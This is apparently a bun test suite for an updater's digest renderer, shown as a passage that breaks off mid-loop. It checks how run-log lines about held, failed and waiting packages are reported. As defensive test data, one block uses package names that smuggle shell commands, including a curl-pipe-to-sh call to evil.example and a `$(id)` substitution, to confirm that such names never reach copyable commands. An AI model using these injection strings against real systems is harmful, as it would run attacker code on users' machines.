import { describe, expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { renderDigest } from "../src/host/digest.ts";
import { lapTimer } from "./machine-speed.ts";
import { summaryLines } from "../src/apply/run-steps.ts";
import { staleItem, type Category } from "../src/apply/kegs.ts";
import { HELD_STATE_WORDS, type HeldState } from "../src/apply/stuck.ts";

const CHECK = "launchd's lists were unreadable, so one of its processes may be a deferred service: read the run log for each process before any restart by hand";
import { parsePrevSummary, readRunBlock } from "../src/host/prev-log.ts";

const QUIET = "=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update\n";
const digest = (log: string) => renderDigest({ host: "studio", date: "2026-11-03", log });
const section = (text: string, title: string) => text.split(`## ${title}\n`)[1]?.split("\n\n")[0]?.trimEnd() ?? "";
const fixture = (n: string) => readFileSync(new URL(`./fixtures/digest/${n}`, import.meta.url), "utf8");

describe("renderDigest: Claude Code after a failed check (OUP-776)", () => {
  test("a version rolled back waits for a person", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update; claude-code: ROLLED BACK to 2.1.0 (check failed on 2.2.0)\n");
    expect(section(text, "Waiting on you")).toContain("claude-code: the check failed on 2.2.0, so it is back on 2.1.0; the next run tries the update again");
  });
});

describe("renderDigest: a staged app bundle", () => {
  test("stands under Waiting on you, never under updated or failed", () => {
    // Fails on: the `staged:` part in digest.ts PARTS (the note fell out of the digest or was read as an update).
    const note = "exampleapp staged: 0.7.1 is ready at /Applications/Example.app.staged-oupdate-0.7.1, a person swaps it (move the old app aside, move this one in, restart)";
    const text = digest(`=== studio summary ===\n  brew: nothing approved for upgrade; ${note}\n  npm:  nothing to update\n`);
    expect(section(text, "Waiting on you")).toContain("- exampleapp: 0.7.1 is ready at /Applications/Example.app.staged-oupdate-0.7.1, a person swaps it");
    expect(section(text, "Updated")).not.toContain("exampleapp");
    expect(text).not.toContain("FAILED");
  });
});

describe("renderDigest: an app bundle with a release block (OUP-744)", () => {
  test("a turn that is not now, a version not judged and a version held are notes, never a wait on a person", () => {
    const notes = "exampleapp waits: before says not now: a backup is running; exampleapp: 0.7.1 not judged, tried again later: no data yet; exampleapp: 0.7.2 is held on this host";
    for (let i = 0; i < 3; i++) {
      const text = digest(`=== studio summary ===\n  brew: nothing approved for upgrade; ${notes}\n  npm:  nothing to update\n`);
      expect(section(text, "Notes")).toContain("- exampleapp: waits, before says not now: a backup is running");
      expect(section(text, "Notes")).toContain("- exampleapp: 0.7.1 not judged, tried again later: no data yet");
      expect(section(text, "Notes")).toContain("- exampleapp: 0.7.2 is held on this host");
      expect(section(text, "Waiting on you")).not.toContain("exampleapp");
      expect(text).not.toContain("stuck");
    }
  });
});

describe("renderDigest", () => {
  test("golden: an update, a hold and a waiting item", () => {
    const text = renderDigest({ host: "studio", date: "2026-11-03", log: fixture("apply.log") });
    expect(text).toBe(fixture("apply.digest.md"));
  });

  test("a hold carries the reason the log gave, one line", () => {
    const text = renderDigest({ host: "studio", date: "2026-11-03", log: fixture("apply.log") });
    expect(text).toContain("- fancy: tap changed after review (tap HEAD moved 1111111111aa → 2222222222bb)");
  });

  test("a formula the reviewer cannot read is held once when the flag notice also names it", () => {
    const log = "  head-tool: cannot read the installed formula's url — manual review — FLAG\n[notify] ⚠️ studio Type B FLAG — head-tool (formula)\n=== studio summary ===\n  brew: FLAGGED; held, reviewer cannot read the formula: example/tap/head-tool\n  npm:  nothing to update\n";
    const text = renderDigest({ host: "studio", date: "2026-11-03", log });
    expect(text.split("\n").filter((l) => l.startsWith("- ") && l.includes("cannot read"))).toHaveLength(1);
    // Without the notice, the summary part alone still lists it.
    const alone = renderDigest({ host: "studio", date: "2026-11-03", log: log.split("\n").filter((l) => !l.includes("[notify]")).join("\n") });
    expect(alone).toContain("- example/tap/head-tool: held, the reviewer cannot read the formula");
  });

  test("the keg-modes note, with and without its failure count, is a note: not unrecognized, nothing waiting", () => {
    // Fails on: the keg-modes part of PARTS in digest.ts: both texts fell through to `unrecognized` under Waiting on you.
    for (const note of ["opened modes of 67 entries in 2 new kegs", "opened modes of 1 entry in 1 new keg", "opened modes of 9 entries in 1 new keg, 3 could not be changed"]) {
      const text = digest(`=== studio summary ===\n  brew: upgraded: good-a; ${note}\n  npm:  nothing to update\n`);
      expect(text).not.toContain("unrecognized");
      expect(section(text, "Waiting on you")).toBe("Nothing waits on you.");
      expect(section(text, "Notes")).toContain(`brew: ${note}`);
      expect(text).toContain("good-a");
    }
    // Anchored at both ends: a different tail is still unrecognized.
    expect(digest("=== studio summary ===\n  brew: upgraded: good-a; opened modes of 3 entries in 1 new keg and more\n  npm:  nothing to update\n")).toContain("unrecognized");
  });

  test("the bun lane's flag part is a known fragment that waits on the reader, never `unrecognized`", () => {
    // Fails on: the `flag: ` part of PARTS in digest.ts: the part fell through to `unrecognized`.
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update\n  bun:  nothing to update; flag: bun.lock could not be read, integrity of current packages not checked\n");
    expect(text).not.toContain("unrecognized");
    expect(text).toContain("bun: bun.lock could not be read, integrity of current packages not checked");
  });

  test("the deferred owner waiter note of a live run is a known fragment, never `unrecognized`", () => {
    // Mutant caught: `waiter deferred` missing from the PARTS table (the fragment fell through to unrecognized under Waiting on you).
    const note = "owner restart waiter deferred to the end of the release checks for org.example.serving (started there unless a restart process is still running as root)";
    const log = `=== studio summary ===\n  brew: upgraded: good-a; STALE KEG: bun(waiting for idle restart 1) still running from a deleted keg; ${note}\n  npm:  nothing to update\n`;
    const text = renderDigest({ host: "studio", date: "2026-11-03", log });
    expect(text).not.toContain("unrecognized");
    expect(text).toContain("owner restart waiter deferred to the end of the release checks for org.example.serving");
  });

  test("a quiet run says nothing needs you", () => {
    const log = "=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update\n";
    const text = renderDigest({ host: "studio", date: "2026-11-03", log });
    expect(text).toContain("Nothing updated.");
    expect(text).toContain("Nothing is held.");
    expect(text).toContain("Nothing waits on you.");
  });

  test("a whole npm batch held names the reviewer's reason", () => {
    const log = "=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — FLAG: postinstall runs curl | sh\n";
    const text = renderDigest({ host: "studio", date: "2026-11-03", log });
    expect(text).toContain("- npm (whole batch): postinstall runs curl | sh");
  });

  test("terminal control characters in a reason are dropped", () => {
    const log = "x: bad \u001b[31mred‮ reason — FLAG\n[notify] ⚠️ studio Type B FLAG — x\n=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update\n";
    const text = renderDigest({ host: "studio", date: "2026-11-03", log });
    expect(text).not.toMatch(/[\u001b‮]/);
    expect(text).toContain("bad red reason");
  });

  test("a long reason is cut by code points, never inside a surrogate pair", () => {
    const log = `x: ${"😀".repeat(300)} — FLAG\n[notify] ⚠️ studio Type B FLAG — x\n${QUIET}`;
    const held = renderDigest({ host: "studio", date: "d", log }).split("\n").find((l) => l.startsWith("- x: "))!;
    expect(held).toBe(`- x: ${"😀".repeat(199)}…`);
  });

  test("no summary block: says the run did not finish", () => {
    const text = renderDigest({ host: "studio", date: "2026-11-03", log: "=== oupdate-shadow studio 2026-11-03 03:00 ===\n" });
    expect(text).toContain("did not reach its summary");
  });

  test("a dry run is labeled and applied nothing", () => {
    const log = "=== studio dry-run summary (nothing applied) ===\n  brew: dry-run OK\n  npm:  nothing to update\n";
    expect(renderDigest({ host: "studio", date: "2026-11-03", log })).toContain("Dry run: nothing was applied.");
  });

  test("a dry run names what a live run would upgrade, and a failed brew update says the list was against the index as it was (OUP-694)", () => {
    // Fails on: the dry-run parts in digest.ts: the names were shown as an unrecognized line, or not at all.
    const would = digest("=== studio dry-run summary (nothing applied) ===\n  brew: dry-run OK; would upgrade: git 2.45.0 -> 2.46.0, libnghttp2 1.61.0 -> 1.62.0\n  npm:  nothing to update\n");
    expect(would).toContain("Dry run: nothing was applied.");
    expect(section(would, "Updated")).toBe("Nothing updated.");
    expect(section(would, "Would update")).toBe("- git 2.45.0 -> 2.46.0\n- libnghttp2 1.61.0 -> 1.62.0");
    expect(would).not.toContain("unrecognized");
    // A prefixed cask's from-version is "bundle <version>" (a space inside the entry), and a cask a live run would hold is a held line, not an update.
    const mixed = digest("=== studio dry-run summary (nothing applied) ===\n  brew: dry-run OK; would upgrade: app bundle 1.0 -> 1.1, git 2.44.0,2.45.0 -> 2.46.0, web 1.0 -> 2.0 (if its restart rule's idle check passes); would hold: sudoapp (needs sudo), busy (running)\n  npm:  nothing to update\n");
    expect(section(mixed, "Would update")).toBe("- app bundle 1.0 -> 1.1\n- git 2.44.0,2.45.0 -> 2.46.0\n- web 1.0 -> 2.0 (if its restart rule's idle check passes)");
    expect(section(mixed, "Held")).toBe("- sudoapp: an upgrade is available, but a live run would hold it (needs sudo)\n- busy: an upgrade is available, but a live run would hold it (running)");
    expect(mixed).not.toContain("unrecognized");
    // A skipped update is its own note, never "failed".
    const skipped = digest("=== studio dry-run summary (nothing applied) ===\n  brew: dry-run OK; brew update skipped (a live apply is running on this host): the list is against the index as it is; would upgrade: git 2.45.0 -> 2.46.0\n  npm:  nothing to update\n");
    expect(skipped).toContain("brew: the dry run's brew update was skipped because a live apply was running on this host; its list is against the index as it is, so newer releases may be missing");
    expect(skipped).not.toContain("failed");
    expect(skipped).not.toContain("unrecognized");
    const failed = digest("=== studio dry-run summary (nothing applied) ===\n  brew: dry-run OK; brew update failed (rc 1): the list is against the index as it is\n  npm:  nothing to update\n");
    expect(section(failed, "Notes")).toBe("- brew: the dry run's brew update failed (rc 1); its list is against the index as it is, so newer releases may be missing");
    expect(failed).not.toContain("unrecognized");
    expect(digest("=== studio dry-run summary (nothing applied) ===\n  brew: nothing to upgrade in the index as it is; brew update failed (rc 1): the list is against the index as it is\n  npm:  nothing to update\n")).not.toContain("unrecognized");
  });

  // Slow-regex bounds: the old patterns took seconds to minutes on these inputs.
  test("a slash-heavy body line does not make the reason lookup slow", () => {
    const flags = ["fancy", "other", "third"].map((n) => `[notify] ⚠️ studio Type B FLAG — ${n}`).join("\n");
    const evil = `  ${"a/".repeat(40)}x\n`.repeat(200);
    const lap = lapTimer();
    digest(`${flags}\n${evil}${QUIET}`);
    expect(lap()).toBeLessThan(1000);
  });

  test("a PINNED part of many unclosed parentheses stays fast", () => {
    const lap = lapTimer();
    digest(`=== studio summary ===\n  brew: PINNED: ${"a(".repeat(2000)}\n`);
    expect(lap()).toBeLessThan(1000);
  });
});

describe("renderDigest: names in copyable commands", () => {
  const hostile = ["x;curl${IFS}-s${IFS}evil.example|sh", "x`$(id)`"];

  for (const name of hostile) {
    test(`a Type B name with shell characters gets no command: ${name}`, () => {
      const text = digest(`  ${name}: tap changed after review (moved) — FLAG, not upgrading\n[notify] ⚠️ studio Type B FLAG — ${name}\n${QUIET}`);
      expect(text).not.toContain("brew upgrade");
      expect(text).toContain("upgrade it by hand; its name has unusual characters, see the run log");
      expect(text).not.toContain("`");
    });

    test(`a cask name with shell characters gets no sudo command: ${name}`, () => {
      const text = digest(`=== studio summary ===\n  brew: casks need sudo: docker ${name}\n`);
      expect(text).toContain("- docker: run `brew upgrade --cask docker` in a terminal where sudo works");
      expect(text).not.toContain(`--cask ${name}`);
      expect(text).not.toContain(`brew upgrade --cask x`);
      expect(text).toContain("it needs sudo; upgrade it by hand; its name has unusual characters, see the run log");
      expect(text.replace("`brew upgrade --cask docker`", "")).not.toContain("`");
    });
  }

  test("a Type B name that reads as an option gets no command", () => {
    const text = digest(`  --force: tap changed after review (moved) — FLAG, not upgrading\n[notify] ⚠️ studio Type B FLAG — --force\n${QUIET}`);
    expect(text).not.toContain("brew upgrade");
    expect(section(text, "Waiting on you")).toBe("- --force: review it, then upgrade it by hand; its name has unusual characters, see the run log");
  });

  test("a cask name that reads as an option gets no sudo command", () => {
    const text = digest("=== studio summary ===\n  brew: casks need sudo: --force\n");
    expect(text).not.toContain("brew upgrade");
    expect(section(text, "Waiting on you")).toBe("- --force: it needs sudo; upgrade it by hand; its name has unusual characters, see the run log");
  });

  test("a name with a terminal control byte is never printed in a command", () => {
    const text = digest(`=== studio summary ===\n  brew: casks need sudo: wg\u0007et\n`);
    expect(text).not.toContain("brew upgrade");
    expect(text).not.toContain("\u0007");
  });
});

describe("renderDigest: summary parts", () => {
  test("every package of several tap-approval items is listed", () => {
    const text = digest("=== studio summary ===\n  brew: FLAGGED — awaiting tap approval: one/tap (alpha 1.0→1.1, review: APPROVE (formula-only, prebuilt)); two/tap (beta 2.0→2.1, review: FLAG); (unresolved tap) (gamma 3→4, review: n/a) — approve a tap by adding it to /etc/taps.tsv; nothing approved for upgrade\n");
    expect(section(text, "Held")).toBe("- alpha: its tap one/tap is not approved yet\n- beta: its tap two/tap is not approved yet\n- gamma: its tap could not be resolved");
    expect(section(text, "Waiting on you")).toContain("- beta: add the tap two/tap to the approved-taps file");
    expect(text).not.toContain("unrecognized");
  });

  test("an untapped tap item: held with the untapped tap and what to do, not as unresolved", () => {
    const text = digest("=== studio summary ===\n  brew: FLAGGED — awaiting tap approval: (untapped other/gone) (other/gone/orph 1.0→1.1, review: n/a); (unresolved tap) (gamma 3→4, review: n/a) — approve a tap by adding it to /etc/taps.tsv; upgraded: gh\n");
    expect(section(text, "Held")).toBe("- other/gone/orph: its tap other/gone is no longer tapped: tap it again or uninstall the formula\n- gamma: its tap could not be resolved");
    expect(text).toContain("other/gone/orph: run brew tap other/gone, or brew uninstall other/gone/orph");
    expect(text).not.toContain("unrecognized");
  });

  test("every Gatekeeper note is listed", () => {
    const text = digest("=== studio summary ===\n  brew: casks upgraded: a b; GATEKEEPER pending: a: 2 unapproved; b: 1 unapproved + 1 dylib; STUCK: c=1(4 runs, since 2026-10-01)\n");
    expect(section(text, "Waiting on you")).toBe("- Gatekeeper: a: 2 unapproved\n- Gatekeeper: b: 1 unapproved + 1 dylib\n- c: pending for 4 runs since 2026-10-01; upgrade it by hand or find what blocks it");
  });

  test("a hold reason quoting a FAILED or ERROR part is one hold and no failure", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — FLAG: postinstall printed a warning; ERROR — install script needs review; FAILED — x; claude-code: 2.4.0\n");
    expect(section(text, "Held")).toBe("- npm (whole batch): postinstall printed a warning; ERROR — install script needs review; FAILED — x");
    expect(section(text, "Waiting on you")).toBe("- npm: read the reason, then update the globals yourself or wait for a newer release");
    expect(section(text, "Notes")).toBe("- claude-code: 2.4.0 (checked)");
  });

  test("a real npm install failure still waits on you, and the shadow report counts it", () => {
    const line = "FAILED — tool; upgraded: other";
    expect(section(digest(`=== studio summary ===\n  brew: nothing to update\n  npm:  ${line}\n`), "Waiting on you")).toContain("tool: the npm step failed; read the run log");
    expect(parsePrevSummary(`=== studio summary ===\n  brew: nothing to update\n  npm:  ${line}\n`, "studio", "shadow")!.npm.failed).toEqual(["tool"]);
  });

  test("the shadow report does not read a failure out of a hold reason", () => {
    const s = parsePrevSummary("=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — FLAG: a warning; FAILED — x; claude-code: 2.4.0\n", "studio", "shadow")!;
    expect(s.npm.failed).toEqual([]);
    expect(s.npm.flagged).toBe(true);
    expect(s.npm.claudeCode).toBe("2.4.0");
  });

  test("the digest and the shadow report read the same npm parts: no failure in a hold that starts like the off-version form", () => {
    const log = "=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — a installed 1, reviewed 2 and more; FAILED — z; claude-code: 2.4.0\n";
    expect(section(digest(log), "Waiting on you")).not.toContain("z: the npm step failed");
    expect(parsePrevSummary(log, "studio", "shadow")!.npm.failed).toEqual([]);
  });

  test("an npm hold reason that starts like a brew tap-approval part is still one npm hold", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — awaiting tap approval: x; FAILED — z; claude-code: 2.4.0\n");
    expect(section(text, "Held")).toBe("- npm (whole batch): awaiting tap approval: x; FAILED — z");
    expect(section(text, "Waiting on you")).toBe("- npm: read the reason, then update the globals yourself or wait for a newer release");
  });

  test("an npm hold reason that starts like a brew skipped-cask part is still one npm hold", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — trusted-tap cask(s) skipped (no cask review path): x; FAILED — z; claude-code: 2.4.0\n");
    expect(section(text, "Held")).toBe("- npm (whole batch): trusted-tap cask(s) skipped (no cask review path): x; FAILED — z");
    expect(section(text, "Waiting on you")).toBe("- npm: read the reason, then update the globals yourself or wait for a newer release");
  });

  test("an npm part that only starts with the letters FLAGGED is no hold", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGEDness; FAILED — z; claude-code: 2.4.0\n");
    expect(text).not.toContain("npm (whole batch)");
    expect(section(text, "Waiting on you")).toContain("z: the npm step failed");
  });

  test("a skipped trusted-tap cask on a brew line is held per cask, plain and flagged", () => {
    for (const part of ["trusted-tap cask(s) skipped (no cask review path): x/y", "FLAGGED — trusted-tap cask(s) skipped (no cask review path): x/y"]) {
      const text = digest(`=== studio summary ===\n  brew: ${part}\n  npm:  nothing to update\n`);
      expect(section(text, "Held")).toBe("- x/y: its tap is trusted but has no cask review path, so it was skipped");
      expect(section(text, "Waiting on you")).toBe("- x/y: check it and upgrade it by hand");
    }
  });

  test("a held reason that contains a semicolon is kept whole", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — FLAG: new or changed install script: a; install script runs unreviewed package files: b (structural pre-gate); claude-code: 2.4.0\n");
    expect(text).toContain("- npm (whole batch): new or changed install script: a; install script runs unreviewed package files: b (structural pre-gate)");
    expect(section(text, "Notes")).toBe("- claude-code: 2.4.0 (checked)");
  });

  test("an npm package installed off its reviewed version is reported as installed, not as a held batch", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  FLAGGED — left-pad installed 1.4.0, reviewed 1.3.0, chalk installed unknown, reviewed 5.0.0\n");
    expect(text).not.toContain("whole batch");
    expect(section(text, "Waiting on you")).toBe("- left-pad: installed at 1.4.0, but the review covered 1.3.0; read the run log\n- chalk: installed at unknown, but the review covered 5.0.0; read the run log");
  });

  const cases: [string, string, string, string][] = [
    ["a quarantined service", "brew", "svc QUARANTINED — unreviewed install, not restarting (/var/q/svc); upgraded: wget", "svc: an unreviewed install is quarantined and not restarted"],
    ["a failed claude-code update", "npm", "nothing to update; claude-code: FAILED (rc=1, on 2.3.0)", "claude-code: its update failed (rc=1, on 2.3.0)"],
    ["a plain brew flag", "brew", "FLAGGED (see notifications)", "brew: the review held something this run"],
    ["the runtime's own package held", "brew", "upgraded: jq; HELD: bun (runs under it)", "bun: the updater runs under it"],
    ["casks left untried", "brew", "casks deferred: firefox zoom", "zoom: left for the end of the run and not tried"],
    ["upgrades stopped by the time box", "brew", "FAILED: pa pb; upgrades stopped by the time box, waiting for the next run: pc pd", "pc: not tried, an earlier upgrade hit the time limit; the next run tries again"],
    ["a formula the reviewer cannot read", "brew", "FAILED: x; held, reviewer cannot read the formula: head-tool", "head-tool: held, the reviewer cannot read the formula; it needs a manual look"],
    ["a failed stale handoff", "brew", "nothing to update; svc stale — FAILED: /x/waiter missing, nothing will restart it", "svc: still runs an old version; FAILED: /x/waiter missing"],
  ];
  for (const [what, lane, line, expected] of cases) {
    test(`a summary part is reported: ${what}`, () => {
      const text = digest(`=== studio summary ===\n  ${lane}: ${line}\n`);
      expect(text).toContain(expected);
      expect(text).not.toContain("unrecognized");
    });
  }

  test("ignored restart records are a waiting line each, a quoted name with a comma stays one", () => {
    const text = digest('=== studio summary ===\n  brew: nothing to update; RESTART RECORDS IGNORED: "a.json", "b, c.json"\n');
    expect(section(text, "Waiting on you")).toBe(
      "- a.json: a file in the pending-restarts directory that is not a formula record is ignored; remove it\n- b, c.json: a file in the pending-restarts directory that is not a formula record is ignored; remove it",
    );
  });

  test("an ignored record named like a summary part stays one waiting line", () => {
    const text = digest('=== studio summary ===\n  brew: nothing to update; RESTART RECORDS IGNORED: "x\\u003b STUCK: evil.json"\n');
    expect(section(text, "Waiting on you")).toBe("- x; STUCK: evil.json: a file in the pending-restarts directory that is not a formula record is ignored; remove it");
    expect(text).not.toContain("unrecognized");
  });

  test("a runtime formula's pending restarts are a line that says why and when they are retried", () => {
    const text = digest("=== studio summary ===\n  brew: upgraded: bun; RESTART PENDING: bun (guard says busy), other (restart of example-service failed)\n");
    expect(section(text, "Waiting on you")).toBe(
      "- bun: upgraded, restart pending (guard says busy); retried at the start of the next run\n- other: upgraded, restart pending (restart of example-service failed); retried at the start of the next run",
    );
    expect(text).not.toContain("unrecognized");
  });

  test("release-check holds are read per item, not split on every space", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; HELD by release check: foo 1.2.3 bar (record unreadable) baz (hold unreadable)\n");
    expect(section(text, "Held")).toBe("- foo: its release check failed on 1.2.3 and it was rolled back; a newer release is tried");
    expect(section(text, "Waiting on you")).toBe(
      "- bar: its release check record is unreadable, so it is held; fix or remove it (see the run log)\n- baz: its release check hold is unreadable, so it is held; fix or remove it (see the run log)",
    );
    expect(text).not.toContain("unrecognized");
  });

  test("a release check that could not judge a version holds it as such, not as a failure", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; HELD by release check: foo (never judged 1.2.3) bar 1.4.0\n");
    expect(section(text, "Held")).toBe(
      "- foo: its release check could not judge 1.2.3 in three tries and it was rolled back; a newer release is tried\n- bar: its release check failed on 1.4.0 and it was rolled back; a newer release is tried",
    );
    expect(text).not.toContain("unrecognized");
  });

  test("a version that was not judged is a note, whatever words the check's last line has, and it does not glue to the note before it", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; release check: gadget 1.3.0 never judged (3 tries), held, 1.2.0 PASS, other: 2.0.0 not judged, tried again later: the check failed with an error\n");
    expect(section(text, "Waiting on you")).not.toContain("release check");
    expect(section(text, "Notes")).toContain("- release check: gadget 1.3.0 never judged (3 tries), held, 1.2.0 PASS");
    expect(section(text, "Notes")).toContain("- release check: other: 2.0.0 not judged, tried again later: the check failed with an error");
  });

  test("a not judged or never judged piece starts a note of its own, also with no colon after the name", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; release check: other: 1.2.0 PASS, gadget 1.3.0 never judged (3 tries), held, widget 2.0.0 not judged, tried again later\n");
    expect(section(text, "Notes")).toContain("- release check: other: 1.2.0 PASS");
    expect(section(text, "Notes")).toContain("- release check: gadget 1.3.0 never judged (3 tries), held");
    expect(section(text, "Notes")).toContain("- release check: widget 2.0.0 not judged, tried again later");
  });

  test("an app bundle record of no configured entry waits on a person; a version that changed while the release was prepared is a note", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; app bundle record of no configured entry: gone: record at /Apps/Gone.app, 1.0.0 → 1.1.0; exampleapp: the installed version changed while the release was prepared\n");
    expect(section(text, "Waiting on you")).toContain("app bundle record of no configured entry: gone: record at /Apps/Gone.app, 1.0.0 → 1.1.0");
    expect(section(text, "Waiting on you")).not.toContain("unrecognized");
    expect(section(text, "Notes")).toContain("exampleapp: the installed version changed while the release was prepared");
    expect(section(text, "Waiting on you")).not.toContain("installed version changed");
  });

  test("a rollback that waits for a version not judged waits on a person, as after a FAIL", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; release check: gadget 1.3.0 not judged, rollback waits (the link could not be read)\n");
    expect(section(text, "Waiting on you")).toContain("release check: gadget 1.3.0 not judged, rollback waits (the link could not be read); read the run log");
  });

  test("claude-code is checked, never listed as updated: the run has no before-version", () => {
    const known = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update; claude-code: 2.4.0\n");
    expect(section(known, "Updated")).toBe("Nothing updated.");
    expect(section(known, "Notes")).toBe("- claude-code: 2.4.0 (checked)");
    const unknown = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update; claude-code: unknown\n");
    expect(section(unknown, "Notes")).toBe("- claude-code: checked; its version could not be read");
    expect(unknown).not.toContain("unrecognized");
    expect(unknown).toContain("Nothing waits on you.");
  });

  test("an undeclared linkage dependency is a note, never waiting on you", () => {
    // Fails on digest.ts' `linkage: undeclared dependencies` part (dropped: "unrecognized" under Waiting on you).
    const text = digest("=== studio summary ===\n  brew: upgraded: redis; linkage: undeclared dependencies, not broken (formula metadata, a reinstall does not change it): git links curl, foo links bar baz\n");
    expect(section(text, "Notes")).toBe("- linkage: git links curl, foo links bar baz (undeclared in the formula, nothing broken; no action)");
    expect(text).not.toContain("Waiting on you\n-");
    expect(text).not.toContain("unrecognized");
  });

  test("stale-keg and linkage notes land where they belong", () => {
    const text = digest(
      "=== studio summary ===\n  brew: upgraded: redis; STALE KEG: postgres(restarted 1, FAILED 1) still running from a deleted keg; restarted onto new keg: redis valkey; STALE KEG: svc handed to waiter (homebrew.mxcl.svc); STALE KEG: pg not handed to waiter (homebrew.mxcl.pg): oupdate is stopping [postgres(3 runs, since 2026-10-30) ]; LINKAGE CHECK FAILED: brew list --formula failed, linkage not checked\n",
    );
    expect(section(text, "Notes")).toBe("- restarted onto the new keg: redis, valkey\n- svc: on a deleted keg, its restart handed to waiter (homebrew.mxcl.svc)");
    expect(section(text, "Waiting on you")).toBe(
      [
        "- postgres: still on a deleted keg for 3 runs since 2026-10-30; restart it by hand",
        "- postgres(restarted 1, FAILED 1): still running from a deleted keg; restart it (see the run log)",
        "- pg: still on a deleted keg and not handed to waiter (homebrew.mxcl.pg): oupdate is stopping; restart it",
        "- LINKAGE CHECK FAILED: brew list --formula failed, linkage not checked; read the run log",
      ].join("\n"),
    );
    expect(text).not.toContain("unrecognized");
  });

  test("a stuck tail on an otherwise empty stale-keg note is still read", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; [pg(4 runs, since 2026-10-29) ]\n");
    expect(section(text, "Waiting on you")).toBe("- pg: still on a deleted keg for 4 runs since 2026-10-29; restart it by hand");
  });

  test("a root-copy host's old daemon on a deleted keg waits with the advice to unload that job, never to restart it, in the first run and in the stuck tail (OUP-711)", () => {
    // Fails on: digest.ts giving "restart it" for the note kegs.ts writes for a root-copy host (describeOutcome "rootcopy").
    const note = "tailscale(this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand)";
    const first = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: ${note} still running from a deleted keg\n`);
    expect(section(first, "Waiting on you")).toBe("- tailscale(this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand): still running from a deleted keg; on a root-copy host it is never restarted here, unload that job (see the run log)");
    expect(first).not.toContain("restart it");
    const stuck = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: ${note} still running from a deleted keg [tailscale(4 runs, since 2026-10-29) ]\n`);
    expect(section(stuck, "Waiting on you")).toContain("- tailscale: still on a deleted keg for 4 runs since 2026-10-29; unload that job by hand, it is never restarted here");
    expect(stuck).not.toContain("restart it by hand");
  });
  test("the advice of a stale-keg item is the same in the note and in the stuck tail, for every mark and every place, one package or three (OUP-711)", () => {
    // Fails on: the tail and the note reading a package's item two ways (digest.ts itemAdvice / staleAdviceOf): a nested bracket in an outcome hid the unread-lists wording from the tail, or an unread-lists item beside another outcome was told to be restarted by hand.
    type Adv = "unload" | "check" | "restart";
    // Every input is what kegs.ts prints for those outcomes (staleItem), never typed by hand.
    const item = (pkg: string, cats: [Category, string[]][]) => staleItem(pkg, new Map(cats.map(([c, ids]) => [c, new Set(ids)])));
    const rows: { mark: string; name: string; item: string; want: Adv }[] = [
      { mark: "root", name: "tailscale", item: item("tailscale", [["rootcopy", ["77"]]]), want: "unload" },
      { mark: "unread", name: "lib", item: item("lib", [["unreadlists", ["5"]]]), want: "check" },
      { mark: "failed", name: "pg", item: item("pg", [["failed", ["x"]]]), want: "restart" },
      { mark: "bare", name: "pg", item: item("pg", []), want: "restart" },
      { mark: "jobs", name: "lib", item: item("lib", [["jobs", ["a (pid 5)"]]]), want: "restart" },
      { mark: "nested + unread", name: "lib", item: item("lib", [["jobs", ["a (pid 5)"]], ["unreadlists", ["6"]]]), want: "check" },
      { mark: "failed + unread", name: "lib", item: item("lib", [["failed", ["x"]], ["unreadlists", ["6"]]]), want: "check" },
      { mark: "orphans + unread", name: "lib", item: item("lib", [["orphans", ["9"]], ["unreadlists", ["6"]]]), want: "check" },
      { mark: "reported + unread", name: "lib", item: item("lib", [["reported", ["9"]], ["unreadlists", ["6"]]]), want: "check" },
      { mark: "busy + unread", name: "lib", item: item("lib", [["busy", ["9"]], ["unreadlists", ["6"]]]), want: "check" },
      { mark: "left + waiting + unread", name: "lib", item: item("lib", [["left", ["9"]], ["waiting", ["8"]], ["unreadlists", ["6"]]]), want: "check" },
    ];
    // Real outcome strings carry no ";" and balanced brackets (the summary parser splits on ";").
    for (const r of rows) expect(r.item).not.toContain(";");
    const NOTE: Record<Adv, string> = { unload: "on a root-copy host it is never restarted here", check: CHECK, restart: "; restart it (see the run log)" };
    const TAIL: Record<Adv, string> = { unload: "unload that job by hand", check: CHECK, restart: "restart it by hand" };
    const fillers = rows.filter((r) => r.mark === "root" || r.mark === "failed");
    let n = 0;
    for (const r of rows) {
      for (const many of [false, true]) {
        const list = many ? [r, ...fillers.filter((f) => f.name !== r.name)] : [r];
        const note = list.map((x) => x.item).join(" ");
        const stuck = list.map((x) => `${x.name}(4 runs, since 2026-10-29) `).join("");
        for (const place of ["note", "tail own part", "tail after another part"]) {
          const line = place === "note" ? `STALE KEG: ${note} still running from a deleted keg`
            : place === "tail own part" ? `STALE KEG: ${note} still running from a deleted keg [${stuck}]`
            : `STALE KEG: ${note} still running from a deleted keg; example stale — restart handed to waiter (pid 5) [${stuck}]`;
          const lines = section(digest(`=== studio summary ===\n  brew: nothing to update; ${line}\n`), "Waiting on you").split("\n");
          for (const x of list) {
